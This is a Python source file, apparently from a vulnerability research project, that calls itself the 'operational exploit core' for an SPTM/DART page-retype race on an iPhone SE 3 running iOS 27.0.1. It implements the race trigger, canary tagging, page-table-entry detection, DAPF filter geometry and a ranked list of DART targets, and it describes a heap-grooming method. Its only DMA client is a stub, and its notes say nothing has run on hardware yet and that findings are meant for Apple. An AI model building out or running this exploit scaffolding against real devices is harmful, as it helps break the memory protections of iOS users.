#!/usr/bin/env python3
"""
sptm_core.py — the operational exploit core (SPTM/DART retype race).

Implements docs/design/BYPASS_DESIGN.md §3.2, §4A-§4D and §6 for iPhone SE 3 (A15,
t8110, iOS 27.0.1 / 24A446, SPTM-820.0.22):

  §4A  mapping acquisition  — allocate canary buffer B, bind it so a DART
       holds translation M, quiesce device traffic.
  §4B  stale-mapping condition — free B CPU-side while the driver-side
       unmap/flush is deferred or racing; groom PA(B) into a protected
       consumer (PT-churn).
  §4C  window exploitation — variant W (knob off: fire any time before
       the DART's next flush) or variant N (knob on: sweep the fire delay
       δ). Single-shot semantics, one transaction per trial.
  §4D  readout & attribution — per-trial canary tag; verdict classes
       canary / pte / fault; PTE structural validation; content-class hash.
  §6   measurement protocol — trial loop parameters mirror
       lab/sptm_toctou_sim.py schema v2 (master seed, per-round seeds, δ
       sweep, verdict classes) so model-derived and hardware-derived JSON
       reports are directly comparable. Console/panic tripwires:
       iommu_read_refcnt … for FTE %p, VIOLATION_T8110_DART_*.

Scope decision (2026-10-26): the core is built in-repo as PRIVATE
operational code. The initial Apple report (METHODOLOGY §8) may still ship
without it; whether this module becomes public is a separate decision.

HONESTY BOUNDARIES — read before trusting any output:

  - Nothing here has been run against a device yet. Nothing is run
    without the operator's explicit go-ahead (device runs need the
    on-device half, which is the Swift port in JBApp/ExploitCore.swift).
  - The default DMA client is a deterministic STUB: it models the benign
    pre-retype read only (canary returned). It cannot produce a hit and
    its reports are marked hardware_measurement: false. A stubbed run
    is a wiring check, not a measurement. The first on-device client
    (AppDmaClient in JBApp/ExploitCore.swift) is in the same honesty
    class: its §4A capture (page-aligned mmap canary buffer) and §4B
    groom (madvise(MADV_FREE)/munmap PT-churn storm) are real, but its
    fire path still models the benign pre-retype read — it also reports
    hardware_measurement: false and can never produce a hit until the
    §4C device-fire path is wired to a §3.1 client stack.
  - A verdict=pte report is only a hardware measurement when produced by
    a real client (hardware_measurement: true). Even then a single hit
    is a window observation, not a demonstrated bypass (§4E write path
    is not implemented).

Usage:

    python3 sptm_core.py                          # print the campaign plan
    python3 sptm_core.py --plan plan.json         # write the plan JSON
    python3 sptm_core.py --stub-run --output r.json --iterations 100 --rounds 5
    python3 sptm_core.py --scan-logs console.log  # tripwire scan, no device
    python3 sptm_core.py --dapf dapf.json         # DAPF slice summary

There is no --device-run yet: the on-device half (JBApp/ExploitCore.swift)
runs as a wiring check only until its fire path is a real device read,
and the core is not run against hardware before the operator's go-ahead.
Swift/Python report parity is pinned by lab/test_swift_core_parity.py.
"""

import argparse
import hashlib
import json
import random
import re
import sys
import time
from dataclasses import dataclass
from typing import List, Optional, Sequence, Tuple

# Schema v2 is shared with the sim: importing the constants (instead of
# redefining them) is what keeps model-derived and hardware-derived JSONs
# comparable. Any drift between the two is a bug.
from lab.sptm_toctou_sim import (
    ALL_VERDICTS,
    CANARY as SIM_CANARY,
    SCHEMA_VERSION,
    VERDICT_CANARY,
    VERDICT_FAULT,
    VERDICT_PTE,
)

# ---------------------------------------------------------------------------
# Device ground truth [O] — WRITEUP §7 / CLAUDE.md "Key established facts"
# ---------------------------------------------------------------------------

PAGE_SIZE = 0x4000            # 16K pages on A15 [O]
VM_BASE = 0x4000             # dart-pmp VM base [O]
VM_SIZE = 0xC0000000         # ~3 GB [O]
VM_LIMIT = VM_BASE + VM_SIZE

# Observed aggregates for the already-read dart-pmp DAPF blob [O]; only
# the aggregate bounds and the largest slice are pinned. Per-DART slice
# lists for all 8 responding DARTs come from the §10.8 dump and live in a
# JSON file consumed by DapfFilter.
DAPF_PMP_COVER_LOW = 0x20001C000     # [O] 15 slices, lowest start
DAPF_PMP_COVER_HIGH = 0x211EEDF07    # [O] highest end (inclusive)
DAPF_PMP_LARGEST = (0x2002C4000, 0x200F1C000)   # [O] largest slice

# Page types served by the retype gate [O — results/sptm_frame_type_enum_24A446.md]
RETYPE_PAGE_TYPES = (11, 17, 35, 37)   # XNU_DEFAULT, XNU_USER_TPRO,
                                      # XNU_KERNEL_RESTRICTED, XNU_CPUTRACE_VA_BUFFER

SECURITY_PROPERTY = (
    "A page marked protected is unreachable by non-secure DMA, "
    "including during retype transitions."
)
SEPARATE_PRIMITIVE_REQUIRED = (
    "A valid physical-address/DART-handle leak and a DMA-capable client "
    "are required; this model supplies neither."
)

EXPERIMENT = "hardware-sptm-dart-retype-race"

# ---------------------------------------------------------------------------
# §6 tripwires [O — BYPASS_DESIGN §6, ROOT_CAUSE tripwire strings]
# ---------------------------------------------------------------------------

TRIPWIRES = {
    # 27.2 assert: iommu_read_refcnt ... for FTE %p
    "fte_iommu_read_refcnt": re.compile(r"iommu_read_refcnt.*for FTE"),
    # T8110_DART violation family (descriptor 0x02701f1b8, table at +0x50)
    "violation_t8110_dart": re.compile(r"VIOLATION_T8110_DART_[A-Z0-9_]+"),
}


def scan_tripwires(text: str) -> List[Tuple[str, int, str]]:
    """Scan console/panic-log text. Returns (tripwire_name, lineno, line)."""
    hits = []
    for lineno, line in enumerate(text.splitlines(), start=1):
        for name, pattern in TRIPWIRES.items():
            if pattern.search(line):
                hits.append((name, lineno, line.strip()))
    return hits

# ---------------------------------------------------------------------------
# §4D readout & attribution
# ---------------------------------------------------------------------------

CANARY_PREFIX = b"SPTM_CANARY_"   # 12 bytes; +4 tag bytes = 16-byte tag

# The sim's fixed canary must never collide with a per-trial tag prefix.
assert SIM_CANARY[:len(CANARY_PREFIX)] != CANARY_PREFIX


class Fault(Exception):
    """A device read did not complete (mapping drained / DAPF-blocked)."""

    def __init__(self, reason: str):
        super().__init__(reason)
        self.reason = reason


def make_tag(rng: random.Random) -> bytes:
    """Per-trial canary tag (§4D): fixed prefix + 4 random bytes."""
    return CANARY_PREFIX + rng.getrandbits(32).to_bytes(4, "little")


def content_class(data: bytes) -> str:
    """§6 content-class hash: truncated sha256 of the readback content."""
    return hashlib.sha256(data).hexdigest()[:16]


# arm64 16K-granule output-address field: For 16K pages the PA bits sit at
# [14:47]; everything above bit 47 (GP/XN/PXN and reserved) is deliberately
# NOT part of the address — see is_kern_pte for how those bits are handled.
PA_FIELD_MASK_16K = 0x0000_FFFF_FFFF_C000


def is_kern_pte(word: int,
                vm_base: int = VM_BASE,
                vm_limit: int = VM_LIMIT) -> bool:
    """Conservative arm64 16K-page PTE structural check [I].

    Enforced, in order:

      * bits [1:0] == 0b11 (valid page);
      * bits [48:63] (attribute bits above the output-address field,
        e.g. GP/XN/PXN) are clear — stricter than a real descriptor
        needs to be, so real descriptors carrying those attributes
        are rejected (the check may under-count, never over-count);
      * the output-address field, bits [14:47], lands inside the
        observed VM geometry (base 0x4000, ~3 GB [O]).

    16K alignment is NOT a separate test: bits [0:13] are not part of
    the output address, so alignment is guaranteed by the field
    position. The check may under-count (attribute combinations are
    not modelled); it cannot over-count canary or zero-filled content.
    """
    if (word & 0b11) != 0b11:
        return False
    if word & ~PA_FIELD_MASK_16K & 0xFFFF_0000_0000_0000:
        return False
    pa = word & PA_FIELD_MASK_16K   # output address: bits 14..47
    return vm_base <= pa < vm_limit


def scan_for_ptes(data: bytes) -> bool:
    """PT-content detector (§4B/§4D): at least half the non-zero 8-byte
    words look like valid PTEs, and there is at least one of them."""
    words = [int.from_bytes(data[i:i + 8], "little")
             for i in range(0, len(data) - len(data) % 8, 8)]
    nonzero = [w for w in words if w]
    if not nonzero:
        return False
    ptes = sum(1 for w in nonzero if is_kern_pte(w))
    return ptes > 0 and ptes >= (len(nonzero) + 1) // 2


def classify_readback(readback: bytes, tag: bytes) -> Tuple[str, bool]:
    """§4D verdict attribution. Returns (verdict, pte_structured).

      canary — readback matches the per-trial canary tag: pre-retype
               read or the groom never recycled the page (benign miss).
      pte    — non-canary content read through the mapping. This is NOT
               by itself proof that page-table entries were observed:
               the verdict only says the readback differs from the
               canary. pte_structured records whether the §4D
               structural check (is_kern_pte / scan_for_ptes) agreed.
      fault  — no completion: mapping drained or DAPF-blocked (§3.2).

    Callers MUST NOT count a hit on the verdict name alone: the §6
    campaign loop treats a trial as a hit only when verdict == pte AND
    pte_structured is True. pte_structured is False for canary and
    fault verdicts.

    (An exceptional read surfaces as verdict=fault; catch Fault at the
    call site and classify explicitly.)
    """
    if len(readback) >= len(tag) and readback[:len(tag)] == tag:
        return VERDICT_CANARY, False
    return VERDICT_PTE, scan_for_ptes(readback)

# ---------------------------------------------------------------------------
# §3.2 DAPF/GAPF geometry — "a stale TLB hit only completes if the accessed
# physical address also passes that DART's DAPF protection filter"
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class DapfSlice:
    start: int  # inclusive
    end: int    # exclusive

    def contains(self, pa: int) -> bool:
        return self.start <= pa < self.end

    @property
    def size(self) -> int:
        return self.end - self.start


class DapfFilter:
    """Per-DART DAPF slice geometry [O for dart-pmp aggregates; the full
    per-DART slice lists come from the §10.8 dump consumed via from_json].

    A readback at PA is completable only if some slice contains PA
    (§3.2); a page whose PA falls outside the target DART's slices fails
    silently — indistinguishable from a drained mapping, which is why
    the fault class merges the two (sim §evaluate_vulnerable).
    """

    def __init__(self, dart: str, slices: Sequence[DapfSlice]):
        self.dart = dart
        self.slices = list(slices)

    @classmethod
    def from_json(cls, path: str) -> "DapfFilter":
        with open(path) as f:
            data = json.load(f)
        def parse(v) -> int:
            return int(v, 0) if isinstance(v, str) else int(v)
        return cls(
            dart=data["dart"],
            slices=[DapfSlice(parse(s["start"]), parse(s["end"]))
                    for s in data.get("slices", [])],
        )

    def contains(self, pa: int) -> bool:
        return any(s.contains(pa) for s in self.slices)

    def first_slice_containing(self, pa: int) -> Optional[DapfSlice]:
        for s in self.slices:
            if s.contains(pa):
                return s
        return None

    def overlaps(self, start: int, end: int) -> Optional[DapfSlice]:
        """First slice overlapping [start, end), or None."""
        for s in self.slices:
            if start < s.end and end > s.start:
                return s
        return None

    def summary(self) -> dict:
        return {
            "dart": self.dart,
            "slice_count": len(self.slices),
            "total_bytes": sum(s.size for s in self.slices),
            "min_start": min((s.start for s in self.slices), default=0),
            "max_end": max((s.end for s in self.slices), default=0),
        }

# ---------------------------------------------------------------------------
# §4A/§4C DMA client interface + trigger
# ---------------------------------------------------------------------------


@dataclass
class TrialOutcome:
    """Everything §6 records for one single-shot trial.

    Three deliberately distinct timing quantities (do not conflate):

      delta          — the REQUESTED protect->access delay: the sleep
                       asked for after free_groom() returns.
      sleep_delay    — the REALIZED groom->fire interval
                       (ts_fire - ts_groom): what delta actually
                       produced, i.e. the race-window positioning.
      trial_duration — the END-TO-END capture->readback interval
                       (ts_readback - ts_capture): whole-trial length,
                       including bind/groom/readback. It is NOT the
                       race-window delay.
    """

    verdict: str
    pte_structured: bool
    content_class: str
    content_len: int
    delta: float            # requested protect->access sleep (seconds)
    sleep_delay: float      # realized groom->fire interval (ts_fire - ts_groom)
    trial_duration: float   # end-to-end capture->readback interval
    ts_capture: float
    ts_groom: float
    ts_fire: float
    ts_readback: float
    note: str = ""


class DmaClient:
    """The §4A/§4B/§4C device-side primitives, as seen by the trigger.

    One instance is one quiesced DMA context on one DART/SID. The on-
    device half (SPBY Helper / the staging stub) implements these against
    the chosen §3.1 client stack — IOUSBHostFamily, IODARTClient, or
    another §3.1 row — and NEVER runs until the operator says go.
    """

    name = "abstract"
    is_hardware = False

    def capture(self, tag: bytes) -> object:
        """§4A: fill buffer B with the canary tag, bind it so the DART
        holds translation M, quiesce device traffic. Returns a handle."""
        raise NotImplementedError

    def free_groom(self, handle: object) -> None:
        """§4B: free B CPU-side while the driver-side unmap/flush is
        deferred or racing, then groom PA(B) into a protected consumer
        (PT-churn: mmap/madvise(MADV_FREE)/munmap storms — §4B)."""
        raise NotImplementedError

    def fire_read(self, handle: object) -> bytes:
        """§4C: fire exactly ONE device read through the stale mapping.
        Returns the readback, or raises Fault if it did not complete."""
        raise NotImplementedError

    def flush(self) -> None:
        """Retire the DART context (variant W: this ends the window)."""
        raise NotImplementedError


class StubDmaClient(DmaClient):
    """Deterministic stand-in: models the benign pre-retype read ONLY.

    fire_read returns the canary buffer untouched, so every trial
    classifies as a miss (verdict=canary). This can never produce a hit
    and every report from it is marked hardware_measurement: false —
    a stubbed run is a wiring check of the trigger/loop/attribution
    path, never a measurement.
    """

    name = "stub"
    is_hardware = False

    def __init__(self, buffer_len: int = PAGE_SIZE):
        self.buffer_len = buffer_len

    def capture(self, tag: bytes) -> bytes:
        return tag * (self.buffer_len // len(tag))

    def free_groom(self, handle: object) -> None:
        pass    # no on-device groom before the go-ahead

    def fire_read(self, handle: object) -> bytes:
        return handle

    def flush(self) -> None:
        pass


class RaceTrigger:
    """§4C single-shot trigger, variant W or N.

    One trial = capture (canary, bind, quiesce) -> free+groom -> fire one
    device read δ seconds after the groom returns -> classify (§4D).

    Variant N (knob on): δ maps the publish->hardware-retire window;
    sweep δ to measure it. Variant W (knob off): no retype-time drain
    exists, the window ends at the DART's next flush on this context —
    keep the SID otherwise idle and record δ for bookkeeping.

    Single-shot semantics: exactly one transaction per trial; iterate.
    """

    def __init__(self, client: DmaClient, clock=time.monotonic,
                 sleeper=time.sleep):
        self.client = client
        self.clock = clock
        self.sleep = sleeper

    def fire(self, rng: random.Random, delta: float) -> TrialOutcome:
        tag = make_tag(rng)
        handle = self.client.capture(tag)
        ts_capture = self.clock()
        self.client.free_groom(handle)
        ts_groom = self.clock()
        if delta > 0:
            self.sleep(delta)
        ts_fire = self.clock()
        try:
            readback = self.client.fire_read(handle)
        except Fault as f:
            readback = None
            note = f.reason
        else:
            note = ""
        ts_readback = self.clock()
        self.client.flush()

        # delta (requested), sleep_delay (realized groom->fire) and
        # trial_duration (end-to-end capture->readback) are recorded
        # separately on purpose — see TrialOutcome.
        if readback is None:
            return TrialOutcome(
                verdict=VERDICT_FAULT, pte_structured=False,
                content_class="", content_len=0, delta=delta,
                sleep_delay=ts_fire - ts_groom,
                trial_duration=ts_readback - ts_capture,
                ts_capture=ts_capture, ts_groom=ts_groom,
                ts_fire=ts_fire, ts_readback=ts_readback, note=note,
            )
        verdict, pte_structured = classify_readback(readback, tag)
        return TrialOutcome(
            verdict=verdict, pte_structured=pte_structured,
            content_class=content_class(readback), content_len=len(readback),
            delta=delta,
            sleep_delay=ts_fire - ts_groom,
            trial_duration=ts_readback - ts_capture,
            ts_capture=ts_capture, ts_groom=ts_groom, ts_fire=ts_fire,
            ts_readback=ts_readback, note=note,
        )

# ---------------------------------------------------------------------------
# §6 measurement protocol — trial loop + report
# ---------------------------------------------------------------------------

VARIANT_W = "W"   # knob off: no retype-time drain; window ends at next flush
VARIANT_N = "N"   # knob on: window ≈ publish->hardware-retire; sweep δ


@dataclass
class TrialRecord:
    trial: int
    round: int
    trial_in_round: int
    outcome: TrialOutcome

    def as_row(self) -> dict:
        o = self.outcome
        return {
            "trial": self.trial,
            "round": self.round,
            "trial_in_round": self.trial_in_round,
            "delta": o.delta,
            "sleep_delay": o.sleep_delay,
            "trial_duration": o.trial_duration,
            "ts_capture": o.ts_capture,
            "ts_groom": o.ts_groom,
            "ts_fire": o.ts_fire,
            "ts_readback": o.ts_readback,
            "verdict": o.verdict,
            "pte_structured": o.pte_structured,
            "content_class": o.content_class,
            "content_len": o.content_len,
            "note": o.note,
        }


def _summarize_rounds(round_rates: Sequence[float]) -> dict:
    import statistics
    if not round_rates:
        return {"min": 0.0, "median": 0.0, "max": 0.0, "population_stdev": 0.0}
    return {
        "min": min(round_rates),
        "median": statistics.median(round_rates),
        "max": max(round_rates),
        "population_stdev": statistics.pstdev(round_rates),
    }


def run_campaign(iterations: int,
                 rounds: int,
                 seed: int,
                 deltas: Sequence[float],
                 client: DmaClient,
                 variant: str = VARIANT_W,
                 dart_id: int = 0x04,
                 sid: int = 0,
                 dapf: Optional[DapfFilter] = None,
                 record_trials: bool = True) -> dict:
    """The §6 trial loop, schema-mirrored with lab/sptm_toctou_sim.py.

    Master seed, per-round seeds, δ sweep and verdict classes are derived
    exactly like the sim's (schema v2) so a model-derived and a
    hardware-derived JSON report are directly comparable. Anything that
    differs between the two reports is a bug in one of them.

    One hardware-side distinction: hits count only trials with
    verdict == pte AND pte_structured == True — the verdict name alone
    is not proof that page-table entries were observed. Raw pte-verdict
    counts (including unstructured non-canary readbacks) stay visible
    in pte_verdicts / verdict_counts.
    """
    if iterations <= 0:
        raise ValueError("iterations must be positive")
    if rounds <= 0:
        raise ValueError("rounds must be positive")
    iterations_per_round = iterations // rounds
    if iterations_per_round == 0:
        raise ValueError("iterations must be at least rounds")
    if iterations_per_round * rounds != iterations:
        raise ValueError("iterations must be divisible by rounds")
    if variant not in (VARIANT_W, VARIANT_N):
        raise ValueError(f"unknown variant {variant!r}")
    if not deltas:
        raise ValueError("deltas must not be empty")

    # Same derivation as the sim: master seed -> one seed per round.
    master = random.Random(seed)
    round_seeds = [master.getrandbits(64) for _ in range(rounds)]

    trigger = RaceTrigger(client)
    results = {}
    trials = {}

    for delta in deltas:
        hits = 0
        pte_verdicts = 0
        first_hit_iter = None
        round_rates = []
        verdict_counts = dict.fromkeys(ALL_VERDICTS, 0)
        delta_trials = []
        trial_index = 0

        for round_index, round_seed in enumerate(round_seeds):
            rng = random.Random(round_seed)
            round_hits = 0
            for trial_in_round in range(iterations_per_round):
                trial_index += 1
                outcome = trigger.fire(rng, delta)
                verdict_counts[outcome.verdict] += 1
                if outcome.verdict == VERDICT_PTE:
                    pte_verdicts += 1
                # A hit requires structural confirmation: the verdict
                # name alone is NOT proof that page-table entries were
                # observed (see classify_readback). pte_verdicts keeps
                # the unstructured verdicts visible instead of silently
                # reclassifying them, so the report can't over-claim
                # while it can't hide the discrepancy either.
                if (outcome.verdict == VERDICT_PTE
                        and outcome.pte_structured):
                    hits += 1
                    round_hits += 1
                    if first_hit_iter is None:
                        first_hit_iter = trial_index
                if record_trials:
                    delta_trials.append(TrialRecord(
                        trial=trial_index, round=round_index + 1,
                        trial_in_round=trial_in_round, outcome=outcome,
                    ).as_row())
            round_rates.append(round_hits / iterations_per_round)

        results[f"delta={delta}"] = {
            "iterations": trial_index,
            "hits": hits,
            "pte_verdicts": pte_verdicts,
            "hit_rate": hits / trial_index if trial_index else 0.0,
            "iterations_to_first_hit": first_hit_iter,
            "round_hit_rates": round_rates,
            "round_spread": _summarize_rounds(round_rates),
            "verdict_counts": verdict_counts,
        }
        if record_trials:
            trials[f"delta={delta}"] = delta_trials

    report = {
        "schema_version": SCHEMA_VERSION,          # imported from the sim
        "experiment": EXPERIMENT,
        "synthetic": False,
        "hardware_measurement": client.is_hardware,
        "trigger": client.name,
        "security_property": SECURITY_PROPERTY,
        "separate_primitive_required": SEPARATE_PRIMITIVE_REQUIRED,
        "configuration": {
            "iterations": iterations,
            "rounds": rounds,
            "iterations_per_round": iterations_per_round,
            "master_seed": seed,
            "round_seeds": round_seeds,
            "protect_access_delays": list(deltas),
            "variant": variant,
            "dart_id": dart_id,
            "sid": sid,
            "client": client.name,
        },
        "results": results,
    }
    if record_trials:
        report["trials"] = trials
    if dapf is not None:
        report["configuration"]["dapf"] = dapf.summary()
    return report

# ---------------------------------------------------------------------------
# Campaign plan + CLI
# ---------------------------------------------------------------------------

# §3.1 candidate table [D, built on O device data]: (dart node, dart-id,
# client stack, verdict role). CANDIDATE order is the campaign's build order.
DART_CANDIDATES = (
    ("dart-usb", 0x04, "IOUSBHostFamily user clients", "primary"),
    ("dart-avd", 0x0D, "VideoToolbox decode sessions", "secondary"),
    ("dart-ane", 0x0F, "ANE user client", "secondary"),
    ("dart-dcp", 0x05, "IOMobileFramebuffer user clients", "tertiary"),
    ("dart-isp", 0x0B, "camera stack", "situational"),
    ("dart-sio", 0x03, "low-power IO peripherals", "weak"),
)

# §2.1: variant W confirmed [O] for 24A446 (no issue-gmmu-tlbis-at-retype in
# the boot DT; sptm_retype skips the entire GMMU drain block when the knob
# is clear) — variant W is the default. Variant N is kept switchable in
# case the SecureDT delivered to SPTM at EL2 differs (§7g).
DEFAULT_VARIANT = VARIANT_W


def build_plan(deltas, iterations, rounds, seed,
               dart="dart-usb", sid=0, variant=None) -> dict:
    variant = variant or DEFAULT_VARIANT
    return {
        "experiment": EXPERIMENT,
        "state": "NOT RUN — awaiting operator go-ahead",
        "variant": variant,
        "target": "iPhone14,6 (D49AP, t8110), iOS 27.0.1 (24A446), "
                   "SPTM-820.0.22",
        "retype_page_types": list(RETYPE_PAGE_TYPES),
        "dart": dart,
        "sid": sid,
        "protect_access_delays": list(deltas),
        "iterations": iterations,
        "rounds": rounds,
        "master_seed": seed,
        "security_property": SECURITY_PROPERTY,
        "tripwires": sorted(TRIPWIRES),
        "candidates": [
            {"node": n, "dart_id": d, "stack": s, "role": r}
            for n, d, s, r in DART_CANDIDATES
        ],
        "honesty": (
            "A stubbed run is a wiring check (hardware_measurement: false) "
            "and can never produce a hit. A pte verdict from a real client "
            "is a window observation, not a demonstrated bypass: the §4E "
            "write path is not implemented."
        ),
    }


def main(argv=None) -> int:
    import argparse

    ap = argparse.ArgumentParser(
        description="SPTM/DART retype-race exploit core (BYPASS_DESIGN §4/§6). "
                    "Nothing runs against the device without the operator's "
                    "go-ahead."
    )
    ap.add_argument("--plan", metavar="PLAN_JSON",
                    help="write the campaign plan JSON and exit")
    ap.add_argument("--stub-run", action="store_true",
                    help="run the trial loop on the deterministic STUB "
                         "(wiring check; report is marked "
                         "hardware_measurement: false)")
    ap.add_argument("--scan-logs", metavar="LOG",
                    help="scan a console/panic log for §6 tripwires and exit")
    ap.add_argument("--dapf", metavar="DAPF_JSON",
                    help="DAPF slice dump (per-DART, §10.8) to summarize")
    ap.add_argument("--output", help="write the report JSON to this path")
    ap.add_argument("--iterations", type=int, default=20_000)
    ap.add_argument("--rounds", type=int, default=20)
    ap.add_argument("--seed", type=lambda x: int(x, 0), default=0x20261022)
    ap.add_argument("--deltas", default="0.0,0.05,0.1",
                    help="comma-separated protect->access delays (δ) to sweep")
    ap.add_argument("--variant", choices=(VARIANT_W, VARIANT_N),
                    default=DEFAULT_VARIANT)
    ap.add_argument("--dart", default="dart-usb", help="target DART node")
    ap.add_argument("--sid", type=int, default=0, help="target SID")
    args = ap.parse_args(argv)

    try:
        deltas = [float(x) for x in args.deltas.split(",")]
    except ValueError:
        ap.error("--deltas must be a comma-separated float list")
    if not deltas:
        ap.error("--deltas must not be empty")

    if args.scan_logs:
        with open(args.scan_logs) as f:
            hits = scan_tripwires(f.read())
        if hits:
            print(f"[+] {len(hits)} tripwire hit(s) in {args.scan_logs}:")
            for name, lineno, line in hits:
                print(f"    [{name}] line {lineno}: {line}")
        else:
            print(f"[*] no tripwire hits in {args.scan_logs}")
        return 1 if hits else 0

    if args.dapf:
        dapf = DapfFilter.from_json(args.dapf)
        s = dapf.summary()
        print(f"[*] DAPF {dapf.dart}: {s['slice_count']} slice(s), "
              f"total {s['total_bytes']:#x} bytes")
        return 0

    plan = build_plan(deltas, args.iterations, args.rounds, args.seed,
                      dart=args.dart, sid=args.sid, variant=args.variant)

    if args.plan:
        with open(args.plan, "w") as f:
            json.dump(plan, f, indent=2, sort_keys=True)
        print(f"[+] campaign plan written: {args.plan} "
              f"(state: {plan['state']})")

    if not args.stub_run:
        print("[*] exploit core ready — nothing runs against the device "
              "until your go-ahead")
        print(f"[*] plan: variant={args.variant} dart={args.dart} "
              f"sid={args.sid} deltas={args.deltas} "
              f"iterations={args.iterations} rounds={args.rounds}")
        return 0

    report = run_campaign(
        iterations=args.iterations, rounds=args.rounds, seed=args.seed,
        deltas=deltas, client=StubDmaClient(), variant=args.variant,
        dart_id=next((d for n, d, _, _ in DART_CANDIDATES
                      if n == args.dart), 0x00),
        sid=args.sid,
    )
    print("[*] stub run (wiring check, hardware_measurement=false)")
    for delta_key, r in report["results"].items():
        counts = " ".join(f"{k}={v}" for k, v in
                          sorted(r["verdict_counts"].items()))
        print(f"    {delta_key}: hits={r['hits']}/{r['iterations']} "
              f"rate={r['hit_rate']:.6f} verdicts({counts})")
    if args.output:
        with open(args.output, "w") as f:
            json.dump(report, f, indent=2, sort_keys=True)
        print(f"[+] report written: {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())




